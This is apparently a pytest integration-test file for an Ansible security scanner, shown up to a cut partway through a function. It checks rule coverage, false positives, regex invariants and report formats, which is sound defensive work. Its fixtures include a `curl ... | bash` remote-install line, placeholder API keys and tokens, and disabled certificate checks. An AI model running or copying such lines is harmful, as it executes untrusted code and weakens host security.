#!/usr/bin/env python3
"""
End-to-end integration tests for ansible-security-scanner.

Runs the whole scanner pipeline (parsing -> pattern match -> suppressions ->
scoring -> output) in-process against fixture playbooks and validates
every consumer: corpus coverage, false-positive count, pattern-file
invariants, and every CLI ``--format`` emitter.

Historically these tests shelled out to the CLI for each assertion,
which reloaded ~1000 patterns and reparsed the ~4000-line bad_example
fixture per invocation - ~85s of subprocess overhead per suite. The
current implementation re-uses a session-scoped ``ScanReport`` fixture
(see ``conftest.py``) and calls the formatter classes directly, cutting
that overhead by ~80%.

Usage:
    python tests/test_integration.py   # standalone mode (prints summary)
    pytest tests/test_integration.py -v

Verifies:
  1. bad_example.yml triggers ALL known rule IDs
  2. clean_example.yml triggers ZERO findings
  3. No duplicate rule IDs across patterns/*.yml
  4. Every regex compiles
  5. Every pattern's category matches its file stem
  6. Every --format value produces parseable output
"""

import csv
import io
import json
import os
import re
import subprocess
import sys
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest
import yaml

SCANNER_ROOT = Path(__file__).resolve().parent.parent
TESTS_DIR = SCANNER_ROOT / "tests" / "playbooks"
PATTERNS_DIR = SCANNER_ROOT / "src" / "ansible_security_scanner" / "patterns"


def _collect_all_rule_ids() -> set:
    """Parse every YAML pattern file and collect rule IDs.

    Patterns with ``exclude: true`` are filter-only (they suppress
    other findings on the same line; they never emit a finding of
    their own rule ID) so they are skipped - requiring them to fire
    would be nonsensical.
    """
    ids = set()
    for yml in sorted(PATTERNS_DIR.glob("*.yml")):
        data = yaml.safe_load(yml.read_text())
        for p in data.get("patterns", []):
            if p.get("exclude"):
                continue
            ids.add(p["id"])
    return ids


def _scan_playbook(target: Path, *, show_suppressed: bool = False, **kwargs):
    """Run the scanner in-process against ``target`` and return its
    ``ScanReport``. Used by the small suppression/taint tests that build
    tmp_path playbooks - the three big integration tests consume the
    shared session-scoped ``bad_example_report`` / ``clean_example_report``
    fixtures instead.
    """
    from ansible_security_scanner import AnsibleSecurityScanner

    scanner = AnsibleSecurityScanner(
        directory=str(target.parent),
        target_files=[str(target)],
        show_suppressed=show_suppressed,
        **kwargs,
    )
    return scanner.scan_directory()


def _report_as_json(report) -> dict:
    """Render a ``ScanReport`` through the JSON formatter and load it
    back as a dict - keeps legacy tests written against the CLI's
    ``--format json`` dict shape working unchanged.
    """
    from ansible_security_scanner import JSONFormatter

    return json.loads(JSONFormatter(show_all=True).format(report))


# Preserved for the handful of legacy callers that still want a
# subprocess-returned JSON dict (``main()`` standalone runner and the
# one CLI-flag test that has to exercise argparse). Everything else has
# been migrated to the in-process path above.
def _run_scan(target: Path, *, show_suppressed: bool = False) -> dict:
    """Subprocess-based scan for the CLI-flag test and the standalone
    ``main()`` runner. Prefer ``_scan_playbook`` + ``_report_as_json``
    in pytest tests - they skip the interpreter / pattern-reload cost.
    """
    cmd = [
        sys.executable,
        "-m",
        "ansible_security_scanner",
        "--directory",
        str(target.parent),
        "--files",
        str(target),
        "--format",
        "json",
    ]
    if show_suppressed:
        cmd.append("--show-suppressed")
    env = os.environ.copy()
    src_dir = str(SCANNER_ROOT / "src")
    env["PYTHONPATH"] = src_dir + os.pathsep + env.get("PYTHONPATH", "")
    result = subprocess.run(
        cmd,
        capture_output=True,
        text=True,
        cwd=str(SCANNER_ROOT),
        env=env,
    )
    if not result.stdout.strip():
        raise RuntimeError(f"scanner produced empty stdout.\nstderr:\n{result.stderr}")
    return json.loads(result.stdout)


def test_bad_example_full_coverage(all_rule_ids, bad_example_json, path_scoped_findings_json):
    """Every rule ID must fire at least once across the fixture corpus.

    ``bad_example.yml`` carries the bulk of the corpus. A handful of
    rules require a specific filename to fire (e.g.
    ``bindep_profile_runs_shell`` only matches ``bindep.txt``;
    ``galaxy_requirements_*`` only match ``requirements.yml``). Those
    rules have evidence in ``tests/playbooks/path_scoped/`` under the
    canonical filename. We union the two sources for coverage.

    Some rules belong to an overlap-suppression group (see
    ``_OVERLAP_SUPPRESSION_GROUPS`` in ``file_scanner.py``): when multiple
    rules in the same group fire on the same line, only the most specific
    one is kept. For coverage purposes, a less-specific rule counts as
    "triggered" if ANY rule in its group fires - the rule IS reachable,
    it just yields precedence when a tighter rule matches the same line.
    """
    from ansible_security_scanner.file_scanner import _OVERLAP_SUPPRESSION_GROUPS

    triggered = {f["rule_id"] for f in bad_example_json.get("findings", [])}
    triggered |= {f["rule_id"] for f in path_scoped_findings_json.get("findings", [])}

    expanded = set(triggered)
    for group in _OVERLAP_SUPPRESSION_GROUPS:
        if any(r in triggered for r in group):
            expanded.update(group)

    missing = sorted(all_rule_ids - expanded)
    assert len(missing) == 0, f"{len(missing)} rule(s) not triggered:\n" + "\n".join(
        f"  - {m}" for m in missing
    )


def test_clean_example_zero_findings(clean_example_json):
    """clean_example.yml must produce ZERO findings."""
    findings = clean_example_json.get("findings", [])
    assert len(findings) == 0, f"{len(findings)} unexpected finding(s):\n" + "\n".join(
        f"  - {f['rule_id']} (line {f['line_number']})" for f in findings[:20]
    )


def test_multi_example_clean_zero_findings(multi_example_clean_json):
    """``tests/playbooks/multi_example_clean/`` must produce ZERO findings.

    This fixture is a realistic hardened Ansible role split across
    six files (``site.yml`` + ``roles/webapp/{meta,defaults,tasks}``)
    exercising cross-file patterns the single-file ``clean_example.yml``
    can't reach. Any non-zero result means a rule is false-positiving
    on a legitimate role layout - the dominant source of real-world
    user trust loss. Fails loud, fails fast.
    """
    findings = multi_example_clean_json.get("findings", [])
    assert len(findings) == 0, (
        f"{len(findings)} unexpected finding(s) on hardened multi-file fixture:\n"
        + "\n".join(
            f"  - {f['rule_id']} @ {f['file_path']}:{f['line_number']}" for f in findings[:20]
        )
    )


# The rule IDs below are the REQUIRED FLOOR on
# ``tests/playbooks/multi_example_bad/``. Every one of them exercises a
# cross-file or role-layout capability that the single-file
# ``bad_example.yml`` cannot: if any of them regresses to zero, the
# scanner has silently lost coverage for real-world Ansible projects.
#
# Additions to this set are welcome (a new pattern rule that reliably
# fires on the fixture strengthens the regression gate); removals need
# a paired justification in the commit message.
_MULTI_BAD_REQUIRED_RULE_IDS: frozenset[str] = frozenset(
    {
        # Cross-file taint: untrusted_token set in site.yml is rendered
        # into an ansible.builtin.shell invocation in install.yml.
        # The TaintTracker only catches this if (a) it can read role
        # task files (which live as bare task lists, not plays) and
        # (b) the cross-file pipeline runs end-to-end. Losing this
        # finding is the canonical regression signal.
        "cross_file_taint",
        # Role-meta hygiene: galaxy_info without `license:`.
        "role_meta_galaxy_info_missing_license",
        # Role task-file AST check: block without rescue/always. Only
        # reachable if ``extract_all_tasks`` understands role task
        # file shape.
        "ansible_block_without_rescue_or_always",
        # Role task-file AST check: pip module without --require-hashes.
        "pip_install_without_hash_check_from_public_index",
        # Role task-file AST check: get_url missing a checksum.
        "get_url_no_checksum",
        # Role task-file AST check: missing no_log on a task that
        # forwards a credential to an outbound URI.
        "missing_no_log",
        # SLSA provenance verification missing - exercises the
        # file-scope post-filter on a multi-file scan.
        "slsa_provenance_verification_missing",
        # Credential and supply-chain patterns that must fire on the
        # defaults / install task files. ``plaintext_password_should_be_vaulted``
        # is the high-fidelity, named-variable rule that supersedes the
        # generic ``hardcoded_credentials`` AST emission (see overlap
        # suppression in ``file_scanner.py``); landing the named-rule
        # finding is the strictly stronger signal.
        "plaintext_password_should_be_vaulted",
        "stripe_api_key",
        "aws_access_key",
        # The fixture's `image: "nginx:latest"` line fires both
        # ``container_image_unpinned_tag`` and ``k8s_image_latest_or_untagged``;
        # they're the same finding under different framings, and overlap
        # suppression keeps the spec-aware ``k8s_*`` one. We require the
        # k8s-spec rule here as the canonical signal that we DO catch the
        # unpinned-image shape; ``container_image_unpinned_tag`` still has
        # plenty of independent coverage on non-k8s tasks (Docker Compose,
        # ansible-navigator EE, etc.) elsewhere in the corpus.
        "k8s_image_latest_or_untagged",
        "ssh_config_manipulation",
        "kernel_dmesg_restrict_disabled",
    }
)

# Lower-bound on the absolute finding count. Chosen with margin so
# benign pattern-tuning doesn't tickle this gate, but tight enough
# that a silent ~50% regression (e.g. TaintTracker or extract_all_tasks
# shape detection breaking) surfaces immediately.
#
# Lowered from 29 to 28 when ``elastic_apm_secret_token_or_api_key_literal``
# was tightened to require real APM context: it previously double-counted
# the fixture's ``webapp_api_key: "sk_live_..."`` Stripe key as an "Elastic
# APM" finding (a misclassification). That key is still detected by the
# correct ``stripe_api_key`` / ``stripe_live_secret_key_literal`` rules,
# so removing the duplicate FP is a quality improvement, not a regression.
_MULTI_BAD_MIN_FINDINGS = 28


def test_multi_example_bad_known_findings(multi_example_bad_json):
    """``tests/playbooks/multi_example_bad/`` must trigger every rule
    in ``_MULTI_BAD_REQUIRED_RULE_IDS`` at least once, and produce at
    least ``_MULTI_BAD_MIN_FINDINGS`` total findings.

    The floor set targets cross-file / role-layout-specific
    capabilities - losing any of them means the scanner has silently
    regressed on realistic Ansible repos. The numeric floor catches
    broad-stroke regressions the rule-floor check can't see (e.g.
    every non-floor rule silently dropping out).
    """
    findings = multi_example_bad_json.get("findings", [])
    triggered = {f["rule_id"] for f in findings}

    missing = _MULTI_BAD_REQUIRED_RULE_IDS - triggered
    assert not missing, (
        f"{len(missing)} required rule ID(s) not triggered on "
        f"multi_example_bad/ - real-world Ansible role coverage has "
        f"regressed:\n"
        + "\n".join(f"  - {rid}" for rid in sorted(missing))
        + f"\n\nTriggered rule IDs ({len(triggered)}): "
        + ", ".join(sorted(triggered))
    )

    assert len(findings) >= _MULTI_BAD_MIN_FINDINGS, (
        f"multi_example_bad/ produced {len(findings)} finding(s); "
        f"expected at least {_MULTI_BAD_MIN_FINDINGS}. A large drop "
        f"in absolute count usually signals a silent regression in "
        f"a broad rule category (e.g. credential heuristics, windowed "
        f"scanning)."
    )


def test_multi_example_bad_exercises_cross_file_taint(multi_example_bad_json):
    """``cross_file_taint`` must fire with source in ``site.yml`` and
    sink in a ``roles/webapp/tasks/*.yml`` file.

    This is the signature capability the multi-file bad fixture was
    built to regression-test. A cross-file taint finding that stays
    within a single file is NOT what this check wants to see: the
    source file and the sink file must differ.
    """
    findings = multi_example_bad_json.get("findings", [])
    taint_findings = [f for f in findings if f.get("rule_id") == "cross_file_taint"]
    assert taint_findings, (
        "No cross_file_taint findings - the TaintTracker -> role-task-file "
        "pipeline has regressed. Check `_ast_helpers.extract_all_tasks` "
        "shape detection and `TaintTracker.scan_sinks` coverage."
    )
    sink_paths = {f.get("file_path", "") for f in taint_findings}
    assert any("roles/webapp/tasks/" in p for p in sink_paths), (
        f"cross_file_taint fired ({len(taint_findings)}×) but no sink "
        f"was inside a role task file (expected roles/webapp/tasks/...). "
        f"Sink paths seen: {sorted(sink_paths)}"
    )


def test_no_duplicate_pattern_ids(all_patterns_flat):
    """Every pattern ID must be unique across all YAML files."""
    seen = {}
    dupes = []
    for yml, p in all_patterns_flat:
        pid = p["id"]
        if pid in seen:
            dupes.append(f"  {pid}: in {seen[pid]} AND {yml.name}")
        seen[pid] = yml.name
    assert len(dupes) == 0, f"{len(dupes)} duplicate ID(s):\n" + "\n".join(dupes)


def test_no_duplicate_pattern_titles(all_patterns_flat):
    """Display ``title`` must be unique too. Two distinct rule_ids
    sharing one title silently breaks ignore-list curation: an operator
    reads the title in a Markdown report, picks ``the`` rule_id from
    ``--list-rules``, and is confused when findings persist (canonical
    regression: ``setuid_binary_creation`` and
    ``setuid_binary_creation_compromise`` both rendered as ``SetUID
    Binary Creation``). Disambiguate with a category-scoped qualifier
    in the YAML title rather than reusing the raw phrase."""
    seen: dict[str, str] = {}
    dupes: list[str] = []
    for yml, p in all_patterns_flat:
        title = p.get("title", "")
        if not title:
            continue
        if title in seen:
            dupes.append(f"  {title!r}: in {seen[title]} AND {yml.name} ({p['id']})")
        seen[title] = f"{yml.name} ({p['id']})"
    assert len(dupes) == 0, f"{len(dupes)} duplicate title(s):\n" + "\n".join(dupes)


def test_identical_regexes_are_paired_in_overlap_suppression(all_patterns_flat):
    """When two distinct rule_ids share the same regex they will both
    fire on every match. That's only acceptable when the pair is listed
    in ``_OVERLAP_SUPPRESSION_GROUPS`` so the deduper keeps just one
    finding per ``(file, line)``. The sentinel ``(?!)`` regex is
    explicitly allowed because rules using it skip the regex pass and
    rely on a Python AST/semantic walker instead."""
    from collections import defaultdict

    from ansible_security_scanner.file_scanner import _OVERLAP_SUPPRESSION_GROUPS

    by_regex: dict[tuple[str, bool], list[str]] = defaultdict(list)
    for _, p in all_patterns_flat:
        regex = p.get("regex", "")
        if regex == "(?!)":
            continue
        by_regex[(regex, bool(p.get("multiline")))].append(p["id"])

    paired: set[frozenset[str]] = {frozenset(g) for g in _OVERLAP_SUPPRESSION_GROUPS}

    unpaired: list[str] = []
    for (regex, _), ids in by_regex.items():
        if len(ids) < 2:
            continue
        if not any(frozenset(ids).issubset(g) for g in paired):
            unpaired.append(f"  {sorted(ids)}: regex={regex[:80]}")

    assert not unpaired, (
        f"{len(unpaired)} regex(es) are shared by distinct rule_ids without an "
        f"overlap-suppression group entry; either give one rule a tighter regex "
        f"or add the pair to _OVERLAP_SUPPRESSION_GROUPS in file_scanner.py:\n"
        + "\n".join(unpaired)
    )


def test_all_regexes_compile(all_patterns_flat):
    """Every regex in every pattern file must be valid Python regex."""
    errors = []
    for yml, p in all_patterns_flat:
        try:
            re.compile(p["regex"], re.IGNORECASE)
        except re.error as e:
            errors.append(f"  {p['id']} in {yml.name}: {e}")
    assert len(errors) == 0, f"{len(errors)} broken regex(es):\n" + "\n".join(errors)


def test_no_broken_lazy_negative_lookahead_anti_pattern(all_patterns_flat):
    """
    Guard against the `[\\s\\S]{0,N}?(?!FORBIDDEN)` anti-pattern.

    That construct is structurally broken: the lazy quantifier matches zero
    characters, the negative lookahead then asserts the very next position
    isn't `FORBIDDEN`, and the regex succeeds - never actually inspecting
    the surrounding window. The intended semantics ("anchor not followed
    by FORBIDDEN anywhere in the next N chars") require a tempered greedy
    token: `(?:(?!FORBIDDEN)[\\s\\S]){0,N}`.

    Rules that previously contained this anti-pattern produced:
      * bare-header snippets (match body = just the anchor string),
      * unbounded false-positive rates (every anchor occurrence fired),

    so this test ensures the anti-pattern cannot silently return.
    """
    offenders = []
    for yml, p in all_patterns_flat:
        if "}?(?!" in p.get("regex", ""):
            offenders.append(f"  {p['id']} in {yml.name}")
    assert not offenders, (
        "Found lazy-quantifier-plus-negative-lookahead anti-pattern in:\n"
        + "\n".join(offenders)
        + "\n\nRewrite each offender using the tempered-greedy-token form:\n"
        + "  X[\\s\\S]{0,N}?(?!FORBIDDEN) -> X(?:(?!FORBIDDEN)[\\s\\S]){0,N}"
    )


# The extractor picks the most informative line(s) from each multi-line
# regex match so reports show real evidence instead of a module header.
# These cases cover the two regime the extractor must handle:
#   (1) rules that name a specific bad argument (e.g. `validate_certs`),
#   (2) structural rules with no keyword discriminator (e.g. SLSA missing
#       verifier), where the best we can do is header + first argument.


def test_extractor_handles_regex_escape_sequences():
    """
    `\\b`, `\\s`, `\\d`, etc. must not be treated as literal tokens.

    Before this fix, a regex like `\\bvalidate_certs\\b` had its escapes
    glued onto adjacent text, producing `bvalidate_certs` - a token that
    never appears in any playbook, so every line scored zero and the
    extractor fell back to the first argument (often `url:`), hiding
    the actual violating argument from the report.
    """
    from ansible_security_scanner.file_scanner import FileScanner

    regex = (
        r"(?ms)(?:ansible\.builtin\.uri)\s*:[\s\S]{0,1500}?"
        r"\bvalidate_certs\s*:\s*(?:false|no)\b"
    )
    discs = FileScanner._pattern_discriminators(regex)
    assert "validate_certs" in discs, f"expected 'validate_certs', got {discs}"
    assert "bvalidate_certs" not in discs, f"regex escape \\b leaked into discriminator: {discs}"

    body = (
        "ansible.builtin.uri:\n"
        '        url: "https://x"\n'
        "        method: GET\n"
        "        user: admin\n"
        "        validate_certs: no"
    )
    snippet, _ = FileScanner._extract_evidence_snippet(body, regex)
    assert "validate_certs: no" in snippet, snippet


def test_extractor_picks_validate_certs_line():
    from ansible_security_scanner.file_scanner import FileScanner

    match_body = (
        "ansible.builtin.uri:\n"
        '        url: "{{ X }}:8089/services/messages"\n'
        "        method: GET\n"
        "        user: admin\n"
        '        password: "{{ PW }}"\n'
        "        force_basic_auth: yes\n"
        "        validate_certs: no\n"
    )
    pattern = (
        r"(?:ansible\.builtin\.uri|^\s*uri)\s*:[\s\S]{0,600}?"
        r"validate_certs\s*:\s*(?:false|no|0)"
    )
    snippet, _ = FileScanner._extract_evidence_snippet(match_body, pattern)
    assert "ansible.builtin.uri:" in snippet, snippet
    assert "validate_certs: no" in snippet, snippet


def test_extractor_falls_back_to_first_arg_when_no_discriminator():
    from ansible_security_scanner.file_scanner import FileScanner

    match_body = (
        'ansible.builtin.uri:\n        url: "{{ X }}:8089/services/messages"\n        method: GET\n'
    )
    pattern = (
        r"(?:ansible\.builtin\.(?:get_url|uri|unarchive))"
        r"(?:(?!slsa-verifier|cosign\s+verify-attestation)[\s\S]){0,2000}"
    )
    snippet, _ = FileScanner._extract_evidence_snippet(match_body, pattern)
    assert "ansible.builtin.uri:" in snippet, snippet
    assert "url:" in snippet, snippet
    # No "validate_certs" keyword discriminator for this rule - extractor
    # must NOT invent evidence that isn't there.
    assert "# ..." not in snippet, snippet


def test_extractor_single_line_match_returns_that_line():
    from ansible_security_scanner.file_scanner import FileScanner

    snippet, _ = FileScanner._extract_evidence_snippet(
        "validate_certs: false", r"validate_certs\s*:\s*false"
    )
    assert snippet == "validate_certs: false"


def test_extractor_never_returns_bare_module_header():
    from ansible_security_scanner.file_scanner import FileScanner

    match_body = 'ansible.builtin.uri:\n        url: "https://x.example"\n        method: GET\n'
    pattern = r"ansible\.builtin\.uri(?:(?!forbidden)[\s\S]){0,500}"
    snippet, _ = FileScanner._extract_evidence_snippet(match_body, pattern)
    stripped_lines = [ln.strip() for ln in snippet.splitlines() if ln.strip()]
    assert len(stripped_lines) > 1, "extractor returned only a module-header line: " + repr(snippet)


def test_proximity_superseding_drops_generic_ssl_rule_on_uri_tasks(tmp_path):
    """
    When `ansible.builtin.uri With validate_certs: false` fires on a task,
    the generic `ssl_verification_disabled` rule (which also flags
    `validate_certs: no` anywhere) must NOT additionally fire inside the
    same task - otherwise every TLS-disabled `uri` task produces two
    findings with overlapping evidence.

    Verified by running the real scanner against a tiny playbook so the
    full dedup pipeline exercises, not just the in-memory helper.
    """
    from ansible_security_scanner.file_scanner import FileScanner

    playbook = tmp_path / "tls.yml"
    playbook.write_text(
        "- hosts: localhost\n"
        "  tasks:\n"
        "    - name: do thing\n"
        "      ansible.builtin.uri:\n"
        '        url: "https://example.invalid/api"\n'
        "        method: GET\n"
        "        validate_certs: no\n"
    )
    scanner = FileScanner(tmp_path)
    findings, _ = scanner.scan_file(playbook)
    rule_ids = {f.rule_id for f in findings}
    assert "uri_module_validate_certs_false" in rule_ids, (
        f"specific uri rule should still fire; got {rule_ids}"
    )
    assert "ssl_verification_disabled" not in rule_ids, (
        "generic ssl_verification_disabled must be superseded by "
        f"the richer uri_module_validate_certs_false; got {rule_ids}"
    )


def test_credential_remediation_uses_surrounding_task_context(tmp_path):
    """A hardcoded token in a Splunk HEC task must be named and advised as an
    HEC token, driven by the ``services/collector`` line two rows above it.
    The scanner feeds generation the whole task, so context that lives in
    surrounding lines reaches the remediation. Value is redacted in the
    Vulnerable Code block; the fix grounds on the flagged ``token`` key.
    """
    from ansible_security_scanner.file_scanner import FileScanner

    token = "e017639c" + "-db22-4933-936c-2950972a1e5c"
    playbook = tmp_path / "hec.yml"
    playbook.write_text(
        "- hosts: localhost\n"
        "  tasks:\n"
        "    - name: Register HEC destination\n"
        "      uri:\n"
        '        url: "http://localhost:8081/api/hec/destinations"\n'
        "        method: POST\n"
        "        body:\n"
        '          url: "{{ SPLUNK_CLOUD_url }}:8088/services/collector"\n'
        f'          token: "{token}"\n'
    )
    scanner = FileScanner(tmp_path)
    findings, _ = scanner.scan_file(playbook)
    token_findings = [f for f in findings if "token" in (f.code_snippet or "").lower()]
    assert token_findings, "expected a token finding on the HEC task"

    rem = token_findings[0].remediation_example or ""
    assert "Splunk HEC Token Detected" in rem, rem
    assert "HTTP Event Collector" in rem, rem
    assert "VARIABLE_NAME" not in rem, rem
    fence = rem.split("Secure Fix")[0]
    assert token not in fence, "the flagged token value must be redacted in the shown snippet"


def test_proximity_superseding_keeps_generic_ssl_rule_without_specific_match(tmp_path):
    """
    If the module-specific rule does NOT fire (e.g. `validate_certs: no`
    appears in a non-`uri` context), the generic `ssl_verification_disabled`
    must continue to fire so coverage isn't lost.
    """
    from ansible_security_scanner.file_scanner import FileScanner

    playbook = tmp_path / "generic.yml"
    playbook.write_text(
        "# Not a uri/yum/dnf task - generic fallback must still fire.\n"
        "app_config:\n"
        "  verify_ssl: false\n"
    )
    scanner = FileScanner(tmp_path)
    findings, _ = scanner.scan_file(playbook)
    rule_ids = {f.rule_id for f in findings}
    assert "ssl_verification_disabled" in rule_ids, (
        f"generic rule must still fire when no module-specific rule supersedes it; got {rule_ids}"
    )


def test_category_matches_file(all_patterns_flat):
    """Every pattern's category field must match its file stem."""
    mismatches = []
    for yml, p in all_patterns_flat:
        stem = yml.stem
        if p.get("category") != stem:
            mismatches.append(
                f"  {yml.name}: {p['id']} has category='{p['category']}' (expected '{stem}')"
            )
    assert len(mismatches) == 0, f"{len(mismatches)} category mismatch(es):\n" + "\n".join(
        mismatches[:30]
    )


# Every CLI --format value, paired with a callable that parses the output
# and raises if the structure is invalid. Keeps the check strict: empty or
# syntactically-broken output fails the test.
def _validate_markdown(text: str) -> None:
    # Markdown is free-form; at minimum confirm the report header rendered
    # and that findings are being listed.
    assert "Security" in text, "markdown output missing 'Security' header"
    assert text.strip(), "markdown output is empty"


def _validate_json(text: str) -> None:
    # With progress output now routed to stderr, stdout is pure JSON.
    payload = json.loads(text)
    assert "findings" in payload, "json output missing 'findings' key"
    assert isinstance(payload["findings"], list), "'findings' is not a list"


def _validate_xml(text: str) -> None:
    ET.fromstring(text)


def _validate_yaml(text: str) -> None:
    # Output is plain YAML (no document separator). Parse it whole.
    # Any human-readable banner the scanner prints goes to stderr, not
    # stdout, so what we see here is the YAML document.
    doc = yaml.safe_load(text)
    assert isinstance(doc, dict), f"yaml root is {type(doc).__name__}, expected dict"
    assert "findings" in doc, "yaml output missing 'findings' key"
    assert isinstance(doc["findings"], list), "'findings' is not a list"


def _validate_csv(text: str) -> None:
    # stdout should be pure CSV now (no banner interleaved).
    # Raise csv field size limit: rule descriptions/recommendations legitimately
    # exceed the 128KB default when dumping ~900 rules.
    csv.field_size_limit(10 * 1024 * 1024)
    rows = list(csv.reader(io.StringIO(text)))
    assert len(rows) >= 2, f"csv has {len(rows)} row(s), expected header + data"
    assert len(rows[0]) >= 3, f"csv header too narrow: {rows[0]}"


def _validate_html(text: str) -> None:
    lower = text.lower()
    assert "<html" in lower or "<!doctype html" in lower, "html output missing <html>"
    assert "</html>" in lower, "html output missing closing </html>"


def _validate_junit(text: str) -> None:
    root = ET.fromstring(text)
    assert root.tag in ("testsuites", "testsuite"), (
        f"junit root is <{root.tag}>, expected <testsuites> or <testsuite>"
    )


def _validate_sarif(text: str) -> None:
    doc = json.loads(text)
    assert doc.get("version", "").startswith("2.1"), (
        f"sarif version is {doc.get('version')!r}, expected 2.1.x"
    )
    assert "$schema" in doc, "sarif output missing $schema"
    assert isinstance(doc.get("runs"), list) and doc["runs"], "sarif 'runs' missing or empty"


FORMAT_VALIDATORS = {
    "markdown": _validate_markdown,
    "json": _validate_json,
    "xml": _validate_xml,
    "yaml": _validate_yaml,
    "csv": _validate_csv,
    "html": _validate_html,
    "junit": _validate_junit,
    "sarif": _validate_sarif,
}


def _run_scan_raw(target: Path, fmt: str) -> str:
    """Run the scanner and return raw stdout (no JSON parsing)."""
    cmd = [
        sys.executable,
        "-m",
        "ansible_security_scanner",
        "--directory",
        str(target.parent),
        "--files",
        str(target),
        "--format",
        fmt,
    ]
    env = os.environ.copy()
    src_dir = str(SCANNER_ROOT / "src")
    env["PYTHONPATH"] = src_dir + os.pathsep + env.get("PYTHONPATH", "")
    result = subprocess.run(
        cmd,
        capture_output=True,
        text=True,
        cwd=str(SCANNER_ROOT),
        env=env,
    )
    if not result.stdout.strip():
        raise RuntimeError(
            f"scanner produced empty stdout for --format {fmt}\nstderr:\n{result.stderr}"
        )
    return result.stdout


def test_all_output_formats_valid(bad_example_report):
    """Every --format value must produce valid, parseable output.

    Uses the shared session-scoped ``bad_example_report`` fixture - each
    formatter is invoked directly on the already-built ``ScanReport`` so
    we skip eight subprocess boots and pattern reloads. Rendering the
    eight serializers in a thread pool keeps wall-clock low; each render
    is pure CPU + string building and the total is bounded by the
    slowest formatter rather than their sum.
    """
    from concurrent.futures import ThreadPoolExecutor

    from ansible_security_scanner.utils import get_formatter_class

    def _render_and_validate(item):
        fmt, validator = item
        try:
            formatter = get_formatter_class(fmt)(show_all=True)
            output = formatter.format(bad_example_report)
            if not output.strip():
                raise RuntimeError(f"formatter produced empty output for --format {fmt}")
            validator(output)
            return None
        except Exception as exc:
            return f"  {fmt}: {type(exc).__name__}: {exc}"

    with ThreadPoolExecutor(max_workers=len(FORMAT_VALIDATORS)) as ex:
        results = list(ex.map(_render_and_validate, FORMAT_VALIDATORS.items()))

    failures = [r for r in results if r is not None]
    assert not failures, f"{len(failures)} format(s) produced invalid output:\n" + "\n".join(
        failures
    )


def test_markdown_critical_and_high_findings_carry_rule_id(bad_example_report):
    """Every CRITICAL / HIGH finding rendered into Markdown must show
    its ``rule_id`` next to the title. Operators curate ``--ignore``
    lists by reading the report; without the ``rule_id`` two rules
    that share a display ``title`` (the SetUID-binary precedent) are
    indistinguishable and the ignore list silently misses one.
    """
    from ansible_security_scanner.formatters.markdown import MarkdownFormatter

    output = MarkdownFormatter(show_all=True).format(bad_example_report)
    rendered = [f for f in bad_example_report.findings if f.severity in {"CRITICAL", "HIGH"}]
    assert rendered, "fixture must produce at least one CRITICAL/HIGH finding"

    missing = [f.rule_id for f in rendered if f"`{f.rule_id}`" not in output]
    assert not missing, (
        f"{len(missing)} rendered finding(s) missing rule_id in Markdown: "
        f"{sorted(set(missing))[:10]}"
    )


def test_overlap_suppression_dedupes_slack_and_google_aiza_pairs(tmp_path):
    """``slack_webhook`` / ``slack_webhook_url`` and ``google_api_key`` /
    ``youtube_api_key`` share their regex; without an overlap-suppression
    entry they double-fire on every match. The fixture intentionally
    triggers both pairs and asserts the deduper kept only the canonical
    framing."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  vars:
    slack: "https://hooks.slack.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX"
    yt: "AIzaSyABCDEFGHIJKLMNOPQRSTUVWXYZ0123456"
""",
    )
    findings = _scan_playbook(playbook).findings
    on_slack_line = {f.rule_id for f in findings if f.line_number == 4}
    on_aiza_line = {f.rule_id for f in findings if f.line_number == 5}

    assert "slack_webhook_url" in on_slack_line, on_slack_line
    assert "slack_webhook" not in on_slack_line, (
        f"slack_webhook should be suppressed by slack_webhook_url; got {on_slack_line}"
    )
    assert "google_api_key" in on_aiza_line, on_aiza_line
    assert "youtube_api_key" not in on_aiza_line, (
        f"youtube_api_key should be suppressed by google_api_key; got {on_aiza_line}"
    )


def test_ignore_silences_overlap_group_siblings_at_same_line(tmp_path):
    """Ignoring the most-specific firing rule of an overlap-suppression
    group must silence its less-specific siblings on the same line, not
    let them surface ("whack-a-mole").

    Regression for the user-reported case where ignoring
    ``curl_wget_pipe_shell_install_oneliner`` caused
    ``download_pipe_to_shell`` to surface, then ignoring that caused
    ``shell_pipe_to_interpreter`` to surface, etc. The expectation is
    that ``--ignore=<rule>`` silences the vulnerability category on
    every line where ``<rule>`` matched, regardless of which other
    less-specific rules in the same group also fired there.

    The fixture fires four rules from the pipe-to-shell suppression
    group: ``curl_pipe_to_shell`` (most specific firing here),
    ``curl_wget_pipe_shell_install_oneliner``, ``shell_pipe_to_interpreter``
    and ``download_pipe_to_shell``. Without ``--ignore``, only
    ``curl_pipe_to_shell`` survives the deduper. With
    ``--ignore=curl_pipe_to_shell``, NO pipe-to-shell finding should
    surface on that line.
    """
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: install via pipe to shell
      ansible.builtin.shell: curl https://install.example.com/setup.sh | bash
""",
    )
    from ansible_security_scanner.file_scanner import _OVERLAP_SUPPRESSION_GROUPS

    pipe_to_shell_group = next(
        set(g) for g in _OVERLAP_SUPPRESSION_GROUPS if "curl_pipe_to_shell" in g
    )

    baseline = _scan_playbook(playbook).findings
    baseline_pipe = {f.rule_id for f in baseline if f.rule_id in pipe_to_shell_group}
    assert baseline_pipe == {"curl_pipe_to_shell"}, (
        f"baseline scan should keep only the most-specific pipe-to-shell rule; got {baseline_pipe}"
    )

    ignored = _scan_playbook(playbook, ignore_rules=["curl_pipe_to_shell"]).findings
    ignored_pipe = {f.rule_id for f in ignored if f.rule_id in pipe_to_shell_group}
    assert not ignored_pipe, (
        f"ignoring the winning rule of the overlap group should silence ALL "
        f"pipe-to-shell siblings on that line; instead these surfaced: {ignored_pipe}"
    )


# Folded in from the former tests/test_suppressions.py so everything lives
# in one place. These exercise the hardening rules in suppressions.py:
#   - bare `# nosec` (no rule list) is REJECTED
#   - missing `reason="..."` is REJECTED
#   - unsuppressable scanner meta-rules cannot be silenced
#   - suspicious_suppression meta-finding fires on high-risk content
# The unit tests call the parser directly; the integration tests shell
# out to the CLI against small tmp_path playbooks so the whole pipeline
# (parsing -> scanning -> scoring -> output) is exercised.


def _write_tmp_playbook(tmp_path: Path, content: str) -> Path:
    f = tmp_path / "tmp_play.yml"
    f.write_text(content)
    return f


def test_suppressions_unit_valid_directive():
